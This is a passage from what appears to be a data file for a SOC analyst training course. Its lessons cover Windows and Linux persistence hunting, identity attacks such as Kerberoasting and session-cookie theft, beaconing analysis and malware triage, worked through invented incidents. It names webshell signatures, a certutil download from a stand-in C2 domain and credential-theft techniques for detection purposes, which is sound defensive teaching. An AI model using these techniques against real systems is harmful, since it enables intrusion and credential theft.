| 02:47:40Z | HKCU Run value TollHelper set | Sysmon 13 |
| 02:49:02Z | First beacon to updates-cdn[.]example | Sysmon 3 + proxy |
A defender who can produce that four-line chain has a finding; a report that skips a link — the classic being a Run key with no file-creation event — has a lead. Note that the same process GUID and user appear in all four rows: that correlation discipline is what survives a challenge from the server owner, the IR lead, or opposing counsel.` },
      ],
      tips: [
        'Event 7045 (service installed) and Sysmon EID 1 (process created) answer different questions — judge the binary path on 7045, then pivot to EID 1 for the process that wrote it.',
        'Judge persistence by the triplet of trigger, action and account context — never by whether the task or key name looks legitimate.',
        'Before calling any Run key, task or service malicious, clear the benign twins: CMDB entry, publisher signature, and the change calendar.',
      ],
      worked: {
        scenario: 'EDR alerts at 02:47Z on a new service installed on FRT-APP-02: service name ftxUpdateSrv, start type automatic, binary path inside the AppData Local folder of the svc-bkp account. Sysmon is onboarded, the host is live, and the CMDB lists no such software.',
        steps: [
          { action: 'Judge the 7045 service installation before pivoting anywhere', detail: 'The 7045 fields show a binary under a user-profile directory (writable by the svc-bkp context), an unsigned 214 KB binary compiled that night, and automatic start — three strikes on the service-legitimacy check. CMDB and software inventory return nothing named ftxUpdateSrv, so the benign-twin checks (SCCM push, vendor updater) all come back negative.' },
          { action: 'Pivot to Sysmon 1 for the installing process', detail: 'The Sysmon 1 timeline for the host shows ftx.exe created 40 seconds before the install by certutil.exe with -urlcache pulling from updates-cdn[.]example, itself a child of mshta.exe launched from a browser session. The 7045 is the persistence moment of a delivery chain, not a standalone mystery.' },
          { action: 'Walk the four-link execution timeline on the host', detail: 'Correlated on one process GUID: 02:45:58Z mshta spawn (Sysmon 1), 02:46:11Z certutil fetch from 198.51.100.206:443 (Sysmon 3), 02:46:40Z ftx.exe written to AppData (Sysmon 11, SHA-256 recorded), 02:47:01Z service install (7045), 02:48:15Z first ftx.exe egress to updates-cdn[.]example. Five links, three sources, one host, one story.' },
          { action: 'Sweep the identical pattern across the whole fleet', detail: 'Fleet queries for the service name, the binary hash and the C2 domain find the identical chain on WS-0142 and two file servers, all within the same hour. Persistence staging is uniform across victims, which confirms a scripted campaign and turns four isolated alerts into one scoped incident.' },
          { action: 'Close out every benign-twin check in written notes', detail: 'The verification notes record each negative in writing: CMDB (no entry), publisher (unsigned), change calendar (no maintenance window), backup vendor (different service name and a Program Files path). Documented negatives are what let containment proceed without a counter-argument from the server owner.' },
        ],
        verdict: 'Confirmed attacker persistence on four hosts: an unsigned service binary dropped by a certutil-under-mshta chain, installed as ftxUpdateSrv, and beaconing to updates-cdn[.]example. Evidence: the correlated 7045, the Sysmon 1/3/11 chain on one process GUID, and fleet-wide hash and domain matches. Unknown: what svc-bkp credentials were exposed on FRT-APP-02 before containment, since the account held local admin rights and its LSASS was not monitored until the EDR policy update three hours later.',
      },
      mistakes: [
        'Confusing Sysmon EID 1 with Event 7045. A new svchost process starting an old service is EID 1; a new service being installed is 7045 — investigating the wrong one produces confident reports about the wrong event.',
        'Clearing a suspicious Run key or task because the name sounds legitimate. TollHelper and PatchCheck differ only in intent; the trigger, action path and account decide, never the label.',
        'Calling a persistence finding malicious without clearing the benign twins. SCCM pushes, vendor updaters and backup agents generate real 7045s, Run values and LSASS access nightly, and an undocumented false positive burns the credibility you need for the real one.',
        'Reporting a Run key with no linked file-creation event as confirmed persistence. Missing links in the install-to-egress chain are leads, and reports that promote leads to findings get falsified the next day.',
      ],
      practice: {
        guided: 'Rebuild the four-link execution timeline for FRT-APP-02 from the supplied Sysmon extracts, writing the timestamp, source and process GUID for each link. Then mark which single link, if missing, would downgrade the finding from confirmed to suspected.',
        challenge: 'You find one 7045 row — service name QuietUpdate, automatic start, binary under ProgramData — at 03:15Z on a host with no change window. Write your five-check benign-twin sequence and state which artifact would most quickly end the investigation either way.',
      },
      takeaway: 'Persistence hunting is the recurring L2 sweep after every Windows finding: Run keys via Sysmon 13, services via 7045 with the EID 1 pivot, tasks via 4698 with their XML, plus WMI subscriptions and COM hijack paths, all judged against the benign twins before the malicious call. The FRT-APP-02 case shows the standard of proof — the install-to-egress chain on one process GUID — that turns four alerts into one scoped incident and survives every review.',
      killChain: ['Installation'],
    },    // ----------------------------------------------------------
    {
      id: 'l2-02', title: 'Linux and macOS investigation', mins: 10,
      objectives: [
        'Execute an ordered Linux compromise sweep across processes, network, persistence, file drops, integrity and accounts.',
        'Reconstruct web compromise stories from auth.log, syslog and access logs, including webshell signatures.',
        'Recognize the smoking-gun pattern of web and service accounts making outbound or interactive connections.',
        'Enumerate macOS persistence locations and the abuse of osascript, curl and stolen session cookies.',
        'Identify anti-forensics tampering and preserve volatile evidence before it degrades.',
      ],
      sections: [
        { h: 'Linux compromise triage: the ordered sweep', md: `A disciplined host sweep in order: (1) \`ps auxf\` — process tree, look for shells under daemons; (2) network: \`ss -tulpn\`, \`lsof -i -P\` — listeners and egress that should not exist; (3) persistence: \`crontab -l\` for every user, \`/etc/cron*\`, \`systemctl list-timers\`, user systemd units, \`~/.ssh/authorized_keys\`; (4) file drops: \`/tmp\`, \`/dev/shm\`, \`/var/tmp\`, recently modified binaries (\`find / -mtime -2 -type f -executable\`); (5) integrity: immutable bits (\`lsattr\`), replaced binaries (debsums/rpm -Va); (6) accounts: new users, UID 0 duplicates, sudoers changes.` },
        { h: 'Reading the logs like a detective', md: `\`/var/log/auth.log\` gives the authentication story: brute-force patterns, successful logins from strange IPs (\`Accepted publickey\`/\`password\`), and \`sudo\` escalation. \`/var/log/syslog\` timestamps correlate system events. Web compromise lives in access logs — look for **odd URI patterns** (long encoded paths, \`/uploads/shell.php\`, \`POST\` spikes to one script), suspicious **user-agents** (\`sqlmap\`, \`python-requests\`, \`curl/\`), and error 500s following successful uploads. \`journalctl --since\` + \`-u <unit>\` reconstructs service-level timelines.` },
        { h: 'Webshells', md: `A webshell is attacker code executing on your web tier. Signatures: new files under web roots (\`find /var/www -mtime -7\`), PHP files containing \`eval(base64_decode\`/\`system(\`/\`passthru\`, unexpected outbound connections from \`www-data\` or \`apache\` processes (the smoking gun — web servers are not SSH clients), and access-log lines showing **parameterized GET/POST to a static-looking file**. Response: isolate, snapshot for forensics, identify entry vector (unpatched CVE? upload bypass? stolen FTP creds?), then sweep every other web root for the same signature.` },
        { h: 'macOS specifics', md: `macOS attacks increasingly mirror enterprise Windows patterns. Telemetry: **Unified Log** (\`log show\`), audit (OpenBSM), and EDR. Persistence locations: **LaunchAgents/LaunchDaemons** (\`~/Library/LaunchAgents\`, \`/Library/Launch*\`), login items, shell profiles. Abuse of legit tools: \`osascript\` (AppleScript execution), \`curl\` download chains, \`dnscrypt\`, and signed-but-abused binaries. Identity risk concentrates in **Entra ID/Okta** sessions — the macOS endpoint often matters as the *origin of a stolen session cookie* (infostealers love Safari/Chrome cookies).` },
        { h: 'Anti-forensics and what it looks like', md: `Attackers tamper: \`rm\` on logs (check file existence vs journal), \`touch -t\` timestamp forging (compare file mtime vs journal/inode metadata), history file truncation (\`HISTSIZE=0\` in env or empty \`.bash_history\` with recent \`w\` activity), hidden files/directories (\`/tmp/. \`, names with leading dots), and **timestomping** of binaries. Anti-forensics is itself evidence — a truncated history is a confession; preserve volatile data (\`ps\`, \`ss\`, memory) before it degrades.` },
      ],
      tips: [
        'The single highest-signal Linux check: outbound connections owned by web/service accounts. A web server process running an SSH client is never legitimate.',
        'Preserve volatile evidence first (ps, ss, memory) — Linux logs and process state do not survive reboots or log rotation.',
      ],
      worked: {
        scenario: 'A web application server meridian-web-03 shows an outbound SSH connection from the apache service account to 203.0.113.44:22 at 03:41 UTC. The host is still live, you have root, and the application owner is asking when it will be back.',
        steps: [
          { action: 'Capture volatile process, socket and session state first', detail: 'ps auxf shows a bash process parented by httpd with a controlling PTY; ss -tulpn shows the established SSH session owned by UID 48 (apache) plus an unexpected listener on 10.0.5.33:4444. Process and socket state are captured first because they die at reboot or isolation, and this host will not stay untouched for long.' },
          { action: 'Walk every persistence location in the sweep order', detail: 'crontab -l for the apache account reveals an entry fetching a remote php resource every 15 minutes into a hidden file under /var/tmp, and /etc/cron.d contains one file not owned by any package. Systemd timers and authorized_keys are clean, so cron is the persistence mechanism — and one mechanism found is never a reason to stop the sweep.' },
          { action: 'Locate the webshell and identify the entry vector', detail: 'A modified-files search across the web root surfaces uploads/avatar.php containing eval(base64_decode) patterns. Access logs show parameterized POSTs to that path with python-requests user agents returning 200 for two weeks, and the upload endpoint lacks an extension allowlist — the entry vector is unrestricted file upload.' },
          { action: 'Scope interactive and lateral exposure from authentication logs', detail: 'auth.log shows the apache account has no valid shell, so the SSH session originated from the webshell process, not an interactive login. No Accepted password lines appear for other accounts in the window and last shows no interactive sessions. Scope so far: one web tier host, one cron implant, one webshell.' },
          { action: 'Quantify what left the host during the session window', detail: 'lsof over the session window and the netflow partner show roughly 40 MB outbound to 203.0.113.44 across three days — consistent with hand-orchestrated database querying, not bulk exfiltration. That sizing changes the severity call and the notification conversations that follow.' },
        ],
        verdict: 'A two-week-old unrestricted file-upload webshell on meridian-web-03 spawned a cron-fetched implant that tunnelled operator access out over SSH from the apache account. Evidence: the webshell file with eval patterns, matching POST sequences in access logs, the cron entry, and the apache-owned SSH session. Not proven: exactly what was read from the database during those sessions, and whether 203.0.113.44 was the only exit node — the PCAP for the window has already rotated off.',
      },
      mistakes: [
        'Calling impossible SSH from a web account a false positive because the server has no users. Web servers are not SSH clients; service-account egress is the highest-signal Linux finding you will ever get.',
        'Trusting an empty history file as evidence of innocence. A truncated .bash_history alongside recent session activity is anti-forensics, and the tampering itself is a finding.',
        'Rebooting or isolating before volatile capture. The process tree, sockets and memory vanish at reboot, and the cron entry behind the implant may never be recoverable from disk alone.',
      ],
      practice: {
        guided: 'Using the meridian-web-03 artifacts, produce the ordered sweep report yourself, naming for each category (processes, network, persistence, drops, integrity, accounts) the one command you would run and what it found here. Finish by writing the single sentence you would put in the ticket to justify treating service-account SSH as confirmed compromise.',
        challenge: 'A journald-only host shows a 2 a.m. systemd timer you do not recognize. Write your evidence-preserving sequence, then decide which two artifacts would most quickly prove whether the timer is vendor maintenance or implant re-arming.',
      },
      takeaway: 'On Linux shifts you will run this sweep on every compromised or suspected host: volatile state first, then network, persistence, drops, integrity and accounts in a fixed order so nothing is skipped under pressure. The webshell-to-cron-to-tunnel pattern from meridian-web-03 is a top-three Linux intrusion shape, and sizing exfiltration in megabytes is what turns a technical finding into a business-credible report.',
      killChain: ['Installation', 'Command and Control', 'Actions on Objectives'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-07', title: 'Identity attacks: Kerberos, tokens, MFA and OAuth', mins: 12,
      objectives: [
        'Recognize Kerberoasting, AS-REP roasting, golden and silver tickets and DCSync from directory event signatures.',
        'Explain why password resets alone do not evict attackers holding hashes, tickets or live sessions.',
        'Triage impossible-travel alerts into session-cookie theft, MFA fatigue or geo and proxy artifacts.',
        'Identify AiTM phishing and OAuth consent abuse from sign-in log and grant patterns.',
        'Execute the identity eviction sequence: revoke sessions, reset, re-enroll, audit grants, hunt origin, scope impact.',
      ],
      sections: [
        { h: 'Kerberos attacks on Active Directory', md: `**Kerberoasting**: request service tickets (any authenticated user can), crack them offline — weak service-account passwords fall in minutes; fix with 25+ char passwords/gMSA. **AS-REP roasting**: accounts with "no pre-auth required" leak crackable hashes. **Golden ticket**: forged TGT using the **KRBTGT** hash — total domain control until KRBTGT resets (twice!). **Silver ticket**: forged service ticket for targeted access. **DCSync**: mimicking DC replication to dump the entire credential database. Detection anchors: event 4769 with RC4 encryption for Kerberoasting, 4768/4769 anomalies, replication attempts from non-DC hosts.` },
        { h: 'Pass-the-hash and friends', md: `Windows authentication leaks reusable material: **Pass-the-Hash** (use the NTLM hash directly, no password needed), **Pass-the-Ticket** (stolen Kerberos tickets), **Overpass-the-hash** (hash → ticket). These are why "reset the password" alone does not evict an attacker — **active sessions and tickets must be revoked too**. Detection: NTLM logons (4624 type 3, NTLM protocol) from unusual hosts/workflows, especially toward servers; 4624 with logon process \`NtLmSsp\` at scale.` },
        { h: 'Impossible travel and session hijack', md: `The "two countries in 8 minutes" pattern usually means one of three things: stolen **session cookies** (infostealer output — MFA was never challenged because the session was already authenticated), credential + MFA fatigue, or a corporate VPN/proxy exit confusing geo. Investigation order: which auth method (session cookie = steal; password+MFA = fatigue/real compromise), device fingerprint vs known device, then session revocation, credential reset, MFA re-enrollment, and a search for the *originating* infostealer infection on the user's endpoints.` },
        { h: 'MFA fatigue and adversary-in-the-middle', md: `**MFA push bombing**: spam approval prompts until a user taps yes (or an org auto-approves). **AiTM phishing**: proxy pages (Evilginx-class) sit between user and the real login, harvesting the **session token** — password AND MFA pass and the attacker still owns the session. Defenses: number matching, phishing-resistant MFA (FIDO2/passkeys — bound to origin, un-phishable), conditional access. Detection from the SOC side: impossible-travel with session-cookie auth, new device fingerprints on privileged accounts, tokens used from hosting-ASNs.` },
        { h: 'Cloud identity: OAuth and consent abuse', md: `Modern identity attacks abuse **trust rather than passwords**: malicious OAuth apps granted "read all mail/files" via consent phishing; stolen tokens replayed from attacker infrastructure; dormant guest accounts reactivated. Red flags in Entra ID sign-in logs: \`Low (or medium) risk\` but new country + new device + hosting ASN; consent grants to apps with broad scopes (\`Mail.Read\`, \`Files.Read.All\`) and publisher unverified. Response: revoke tokens/sessions, disable the app grant, review mailbox rules and forwarding the app may have planted.` },
        { h: 'Identity incident response order', md: `The eviction sequence that actually works: (1) **revoke sessions/tokens first** (kills current access), (2) reset the password, (3) re-enroll MFA if token theft suspected, (4) audit and remove OAuth grants + mailbox rules/forwarding, (5) hunt for the origin (endpoint infostealer? phishing? AiTM?), (6) check what the identity touched while owned (mail, files, admin actions) — that is your breach scope. Doing (2) without (1) leaves the attacker comfortably inside the existing session.` },
      ],
      tips: [
        'Password reset alone does not evict an attacker — active sessions and Kerberos tickets survive it. Revoke sessions/tokens FIRST, then reset.',
        'Impossible travel authenticated by session cookie means infostealer. Pivot to hunting the endpoint for the stealer infection, not just the login anomaly.',
      ],
      worked: {
        scenario: 'Entra ID flags impossible travel for d.okafor (finance controller): a successful sign-in from 198.51.100.210 in a hosting ASN, 11 minutes after her normal Amsterdam VPN login, with MFA satisfied. L1 locked the account; your job is to determine how the attacker got in and what they touched.',
        steps: [
          { action: 'Determine the authentication method behind the anomalous sign-in', detail: 'The suspicious sign-in shows session-cookie authentication, not a fresh credential challenge — MFA was never re-evaluated because a stolen session token did the authenticating. That single field points to infostealer theft rather than MFA fatigue or password spraying.' },
          { action: 'Compare device fingerprints across both the legitimate and anomalous sign-ins', detail: 'The Amsterdam login shows her managed laptop device ID; the hosting-ASN login shows an unknown Windows Chrome fingerprint never seen on her profile. Two devices, one session cookie — the cookie was harvested and replayed from different hardware.' },
          { action: 'Scope what the stolen session touched in the tenant', detail: 'Mailbox audit logs show 340 message reads over 40 minutes including two finance-closing threads, a new inbox rule moving messages containing the word invoice into an RSS folder, and one auto-forward attempt blocked by policy. Session file activity: 12 downloads from a SharePoint finance library. That is the breach scope, in evidence.' },
          { action: 'Hunt the infostealer origin on her enrolled endpoints', detail: 'EDR on her laptop shows an unsupported Chrome extension installed 3 days prior, and the same infostealer family JA3 appears in proxy logs that night. The origin is an endpoint stealer, which puts her other browser profiles and any unmanaged device she used into scope as well.' },
          { action: 'Drive the six-step eviction sequence in strict order', detail: 'Revoke all refresh tokens and sessions first, then reset the password, require MFA re-enrollment, remove the inbox rule, audit and revoke any OAuth grants the session approved, and only then unlock the account. Resetting the password alone would have left the attacker working inside the live token.' },
        ],
        verdict: 'Session-cookie theft by an endpoint infostealer, replayed from 198.51.100.210: proven by cookie-based authentication on the anomalous sign-in, an unknown device fingerprint, and matching stealer telemetry on her laptop. Confirmed impact: 340 mailbox reads, one persistence inbox rule, 12 file downloads. Unknown: whether the 12 downloaded documents were re-uploaded anywhere — download does not prove exfiltration, and nothing can disprove it either.',
      },
      mistakes: [
        'Resetting the password and declaring the user safe. Sessions and refresh tokens survive password resets; eviction requires revocation first or the attacker keeps working.',
        'Reading impossible travel as always malicious, or always false positive. VPN exits and mobile roaming create real false positives — the auth method and device fingerprint fields decide, not the geography alone.',
        'Scoping identity incidents to the login event. The mailbox rules, OAuth grants and file activity performed by the session are the actual breach, and they persist after the session dies.',
      ],
      practice: {
        guided: 'Using the d.okafor sign-in extract, write the three-field analysis (auth method, device fingerprint, ASN) that classifies the alert. Then sequence the six eviction steps in the correct order with a one-line reason for each.',
        challenge: 'A service account with a 90-day-old password shows 4769 RC4 ticket requests from three hosts at 3 a.m. Name the technique, cite the event fields you would reference, and state the one directory-side and one credential-side action that actually removes the access.',
      },
      takeaway: 'Identity is where most modern incidents actually start and end, and this sequence — classify by auth method and fingerprint, scope by session activity, evict with token revocation before password reset — is the daily L2 workflow. The d.okafor case is the classic shape: MFA satisfied, account still owned, because the session token, not the password, was the stolen credential.',
      killChain: ['Delivery', 'Actions on Objectives'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-03', title: 'Network traffic analysis: pcap, Wireshark and Zeek', mins: 12,
      objectives: [
        'Justify when packet-level evidence is required and request captures before retention rolls off.',
        'Drive Wireshark with the five core filters and follow TCP streams to read attack transcripts.',
        'Interpret TLS metadata (SNI, JA3/JA4, certificate age) to identify C2 inside encrypted traffic.',
        'Prove beaconing quantitatively using interval regularity (coefficient of variation) plus corroborators.',
        'Recognize tunneling and exfiltration patterns including DNS, ICMP, domain fronting and QUIC.',
      ],
      sections: [
        { h: 'Why packet-level evidence beats logs alone', md: `Logs tell you what a *sensor* thought happened; a **pcap** tells you what actually crossed the wire. L2 pulls pcaps when: logs disagree with each other, malware behavior needs confirming (what did that beacon actually send?), data exfiltration needs quantifying (bytes out, exactly), or an intruder may have planted fake log events. Full packet capture is expensive — most shops capture selectively (DMZ, egress, DMZ-to-core) and retain days, so request captures **early** before they roll off.` },
        { h: 'Wireshark: the five filters that do 90% of the work', md: `\`\`\`
ip.addr == 203.0.113.7            # everything to/from a host
http.request                       # all web requests
dns                                # DNS story
tcp.flags.syn == 1 && tcp.flags.ack == 0   # connection attempts (scans)
tcp.stream eq 42                   # follow one conversation
\`\`\`
Method for any investigation: filter the suspect host → sort by time → **Follow TCP stream** on the interesting conversation → read the request/response exchange like a transcript. Export objects (File → Export Objects → HTTP) to recover payloads without leaving Wireshark.` },
        { h: 'TLS-encrypted traffic: read the metadata', md: `You can still see: the **SNI** (destination hostname), **JA3 client / JA3S server** fingerprints (identify the TLS client library — malware differs from browsers), certificate details (self-signed? wildcard? fresh?), connection timing and volume. A "browser" process presenting a Python-requests JA3 is a lie; a fresh domain with a Let's Encrypt cert and non-browser JA3 is your C2. **JA3/JA4** matching against threat intel feeds is the modern pivot.` },
        { h: 'Zeek: network metadata at scale', md: `**Zeek** (formerly Bro) generates structured logs from traffic: \`conn.log\` (every connection: who, where, bytes, duration), \`dns.log\`, \`http.log\`, \`ssl.log\` (incl. JA3), \`files.log\` (file transfers carved from traffic, with hashes!), and \`weird.log\`. Zeek turns a pcap problem into a *query* problem: "all SSL connections to domains registered < 30 days ago" or "conn.log pairs with near-identical byte counts every 60s" — the beaconing hunt in one join.` },
        { h: 'Beaconing math: proving C2 with data', md: `Beacon detection = **interval regularity + low jitter + long dwell**. In \`conn.log\`, group by (src, dst, dst_port); compute the **standard deviation of inter-connection deltas** relative to the mean (coefficient of variation). Human traffic is bursty (high CV); machine callbacks are metronomic (low CV). Add corroborators before declaring: destination domain age, JA3 match, bytes-per-session pattern, and the process on the endpoint (EDR join). One regular beacon is suggestive; three independent corroborators is a finding.` },
        { h: 'Tunneling and exfil patterns', md: `- **DNS tunneling**: many TXT queries to one domain, high-entropy subdomains, unusual query lengths (>50 chars)
- **ICMP tunneling**: oversized, constant-size ICMP payloads
- **Domain fronting**: SNI of a legit CDN, Host header of the C2
- **Slow-drip exfil**: small persistent outbound transfers to cloud storage (fronting on archive/backup endpoints)
- **QUIC abuse**: everything above on UDP/443, invisible to TCP-only appliances
The quantitative question for each: bytes out over time, versus that host's own baseline.` },
      ],
      tips: [
        'Request pcaps early — capture retention is usually days, and the moment you need it most is the moment it is already rolling off.',
        'CV (stddev/mean) of connection intervals under ~0.2 with dozens of samples = machine-timed. Then corroborate with domain age and JA3 before declaring C2.',
      ],
      worked: {
        scenario: 'L1 escalates WS-FIN-07 for reaching cdn-sync[.]example every 75 seconds for six hours. Proxy logs look clean — HTTPS, no category hits. You have Zeek logs for the segment and a 24-hour pcap ring.',
        steps: [
          { action: 'Extract the conn.log pattern for the suspect pair', detail: 'Zeek conn.log filtered on WS-FIN-07 and the destination shows 288 connections over 6 hours, mean inter-connection delta 75.2 seconds, standard deviation 8.9 — a coefficient of variation near 0.12. Human browsing is bursty with CV well above 0.5; this is machine timing.' },
          { action: 'Read the TLS handshake fingerprint', detail: 'ssl.log shows the client JA3 for these sessions matches a Go HTTP library, not any browser build in your JA3 inventory, and the certificate for the destination domain was issued 9 days ago to a freshly registered name. Encrypted, yes — anonymous, no: the metadata already tells a story.' },
          { action: 'Corroborate on the endpoint side', detail: 'EDR joins the destination to a single process: sync-helper.exe running from AppData Roaming, started at boot. Process attribution, domain age and JA3 now form three independent corroborators, which is the threshold this SOC requires before the word C2 is used.' },
          { action: 'Quantify bytes per session and check for exfil', detail: 'Bytes per session hover between 900 and 1400 outbound with occasional 40 KB spikes — heartbeat plus tasking. The spikes correlate with command responses rather than document-sized uploads, so bulk collection is not evidenced in this window.' },
          { action: 'Sanity-check against benign explanations', detail: 'The change calendar shows no vendor sync rollout, the CMDB lists no software named sync-helper, and the domain is not on the sanctioned SaaS list. Killing the boring explanation is what makes the C2 call defensible in review.' },
        ],
        verdict: 'WS-FIN-07 runs a C2 implant: metronomic 75-second beacons (CV 0.12), a 9-day-old domain, a Go-library JA3 unknown to your inventory, and an unsanctioned AppData binary owning the traffic. The three corroborators agree independently from conn.log timing, ssl.log fingerprints and EDR attribution. Unknown: what tasking the implant executed during the byte spikes, because the pcap ring retained only the final 24 of the 14 dwell days.',
      },
      mistakes: [
        'Declaring C2 from interval regularity alone. One corroborator is a hypothesis; the SOC standard is three independent ones — timing, fingerprint, endpoint process — before the C2 word appears in a ticket.',
        'Treating encrypted as invisible. SNI, JA3, certificate age and byte patterns remain visible and usually decide the case; giving up because payloads are unreadable is an unsupported conclusion in reverse.',
        'Chasing one weird packet. A single oversized ICMP or one odd DNS query is usually noise; patterns held over time and corroborated across sources are the evidence units that survive review.',
      ],
      practice: {
        guided: 'From the supplied conn.log extract, compute the inter-connection deltas for the WS-FIN-07 pair and derive the coefficient of variation by hand. Then list the three corroborators from the lesson that apply here and name the one you still lack.',
        challenge: 'A host sends DNS TXT queries with 60-character high-entropy subdomains to one authoritative server, four per minute. State whether that meets your tunneling threshold, name the two Zeek logs you would join, and write the one-sentence escalation to the IR lead.',
      },
      takeaway: 'This is the lesson you run whenever endpoint telemetry is missing, untrusted or disputed: conn.log timing math, TLS fingerprint pivots and stream transcripts decide C2 calls that logs alone cannot. The 75-second beacon on WS-FIN-07 is a realistic shape — most real C2 sits between 30 and 300 seconds with low jitter — and the three-corroborator discipline keeps your C2 declarations standing in post-incident review.',
      killChain: ['Command and Control', 'Actions on Objectives'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-06', title: 'Malware triage and families', mins: 10,
      objectives: [
        'Answer the five triage questions (what, behavior, origin, spread, IOCs) without full reverse engineering.',
        'Dissect a staged delivery chain into dropper, loader and payload and hunt each stage.',
        'Recognize infostealer, RAT, loader, ransomware and wiper families and the response each demands.',
        'Detonate samples safely and read sandbox reports with sandbox-awareness skepticism.',
        'Apply the ransomware playbook points: isolation, backup status, preservation and pre-encryption hunting.',
      ],
      sections: [
        { h: 'Triage ≠ full RE: what L2 must extract', md: `L2 malware triage answers five questions, not "reverse the binary": (1) **What is it?** family/class via TI and sandbox; (2) **What does it do?** behaviors that matter — persistence, C2, credential access; (3) **Where did it come from?** dropper chain and entry vector; (4) **Where else is it?** sweep by hash, then by *behavior* (hashes mutate); (5) **What IOCs do we extract?** domains, IPs, mutexes, JA3, persistence locations. Full reverse-engineering is L3/malware-team work.` },
        { h: 'The delivery chain: droppers, loaders, payload', md: `Modern malware is staged: a **dropper** (small, often script or macro) fetches a **loader/stager** (packs/unpacks in memory) which runs the **payload** (stealer/RAT/ransomware). Each stage may live on disk only briefly — hence "fileless" attacks that keep everything in PowerShell/memory. Investigation consequence: the hash you caught is *one stage*; hunt the neighbors (what downloaded it? what did it download? what did it inject into?). A single-stage hunt is how patient zero's peers stay compromised.` },
        { h: 'Families you should recognize on sight', md: `- **Infostealers** (RedLine, Raccoon, Lumma): grab browser passwords/cookies; follow-up = session hijack logins
- **RATs** (AsyncRAT, Quasar, Remcos): full remote control, keylogging
- **Loaders** (Emotet-class, Qakbot heritage): distribute whatever pays
- **Ransomware** (LockBit-class, BlackCat/ALPHV): encrypt + double-extort; exfil happens *before* encryption
- **Wipers**: destruction, no ransom — nation-state flavored
Family identification guides response: a stealer means credential resets everywhere; a RAT means host rebuild + C2 blocking; ransomware means IR activation and executive escalation immediately.` },
        { h: 'Sandboxing and detonation discipline', md: `Detonate **only** in isolated VMs or commercial sandboxes (ANY.RUN, vendor detonation), never on corporate endpoints or "a spare laptop". Read the sandbox report in order: network (C2? exfil?), filesystem (drops? persistence?), registry, process tree, then **mutexes and JA3** — the best sweep pivots. Caveats: modern malware **detects sandboxes** (sleeps, checks for VM artifacts, geofences) — a boring detonation is not an all-clear, only one data point. Pair with static TI on the hash and strings.` },
        { h: 'Ransomware-specific playbook points', md: `The moment ransomware is suspected: (1) isolate — network containment on affected hosts *before* anything else (it spreads laterally via SMB in minutes); (2) check **backups immediately** (offline/immutable status determines the company's fate); (3) preserve evidence (ransom notes, encrypted samples, C2 IOCs); (4) engage IR leadership, legal, and executives — extortion is a business crisis, not just IT; (5) hunt for the *pre-encryption* intrusions: ransomware is the finale; the actor was usually inside for weeks (exfil, credential theft, initial access brokering). Never pay-rush: legal/comms own that decision, not the SOC.` },
      ],
      tips: [
        'A quiet sandbox detonation is NOT an all-clear — modern malware sandboxes-detects and sandboxes-sleeps. Corroborate with TI, strings, and the delivery chain.',
        'When you catch ransomware encryption in progress, network isolation beats forensics. You cannot investigate an estate that finished encrypting.',
      ],
      worked: {
        scenario: 'EDR quarantined invoice_scan.exe from a user download on ACCT-WS-11 after it reached 203.0.113.90:80 and set an HKCU Run key. The hash is unknown to TI feeds and the user says only that they opened a shipment invoice.',
        steps: [
          { action: 'Answer what it is with static signals first', detail: 'The PE is a 380 KB .NET binary compiled 4 days ago, icon mimicking a PDF reader, no valid signature. TI feeds have no hash history — typical for loader-stage malware that recompiles hourly — so family identification must come from behavior, not a brand lookup.' },
          { action: 'Extract the behaviors from endpoint telemetry before detonation', detail: 'Telemetry already answers the essentials: a Sysmon 13 HKCU Run value named UpdateSvc pointing into AppData Roaming, Sysmon 3 connections to 203.0.113.90:80 at roughly 55-second intervals, no LSASS access, and no SMB lateral connections. That profile is C2 beaconing with persistence and no evidenced credential access.' },
          { action: 'Detonate once in a controlled sandbox for the missing IOC set', detail: 'One controlled detonation surfaces the C2 domain updates-svc[.]example, a mutex named toll-mtx, a second-stage fetch URL, and a JA3 matching a known .NET RAT loader. The sample sleeps 4 minutes before acting, which the report notes — a quiet first minute in the sandbox was expected, not an all-clear.' },
          { action: 'Sweep by behavior because the hash will mutate', detail: 'Fleet queries for the mutex, the Run value name, and the C2 domain find the same pattern on 6 more hosts, all inside the same 90-minute window after a shared mail campaign. A hash-only sweep would have found exactly one host.' },
          { action: 'Classify the malware family and route the response', detail: 'The behavior profile (beaconing, persistent, credential-free so far) matches a RAT loader, so response is host rebuild for the seven endpoints, C2 domain and IP blocking, conditional credential resets, and a same-day IOC package (domain, IP, mutex, JA3) to detection engineering.' },
        ],
        verdict: 'The sample is a staged RAT loader with persistence and beaconing across seven hosts, identified by behavior (Run key, 55-second cadence, mutex, JA3) rather than any hash hit. Evidence: endpoint telemetry, one controlled detonation, and fleet-wide behavioral sweeps. Unknown: whether any host progressed past the loader to a payload stage with credential access, because EDR blocked execution early on most endpoints — blocked process tree retention needs review before that question closes.',
      },
      mistakes: [
        'Clearing a sample because a sandbox run looked boring. Sandbox-aware malware sleeps and evades; a quiet detonation is one data point, never an all-clear.',
        'Sweeping only by hash. Loader-stage binaries recompile faster than feeds update; the mutex, Run value name and JA3 outlive any single hash.',
        'Announcing a family from a lookalike icon or file name. Invoice and scan-named files are social engineering, not classification — behavior is the only defensible classifier.',
      ],
      practice: {
        guided: 'From the ACCT-WS-11 telemetry extract, fill in the five triage questions yourself and mark which ones required detonation versus which the endpoint telemetry already answered. Then write the family classification with your confidence level.',
        challenge: 'A sandbox sample shows no network activity for 10 minutes, then encrypts a decoy canary directory. Write the triage verdict with confidence, cite the two artifacts that support it, and state the immediate action you would page the IR lead about.',
      },
      takeaway: 'Triage on shift is exactly these five questions under time pressure: classify by behavior, hunt the stages around the caught hash, detonate once in a safe place for the IOCs that telemetry lacks, and sweep behaviorally fleet-wide. The ACCT-WS-11 case is the common shape — one alert, seven hosts — and the family-to-response mapping (stealer means resets, RAT means rebuild, ransomware means IR activation) is the decision you will actually make.',
      killChain: ['Delivery', 'Installation', 'Command and Control'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-05', title: 'Threat intelligence operations', mins: 10,
      objectives: [
        'Distinguish strategic, operational and tactical intelligence and route each to its SOC consumer.',
        'Rank indicators using the Pyramid of Pain and climb above raw hashes and IPs in escalations.',
        'Manage IOC lifecycles with confidence scoring, source attribution and scheduled decay.',
        'Consume vendor attribution with professional skepticism while copying TTPs into detection work.',
        'Feed and consume STIX/TAXII and MISP workflows, including intel produced from your own incidents.',
      ],
      sections: [
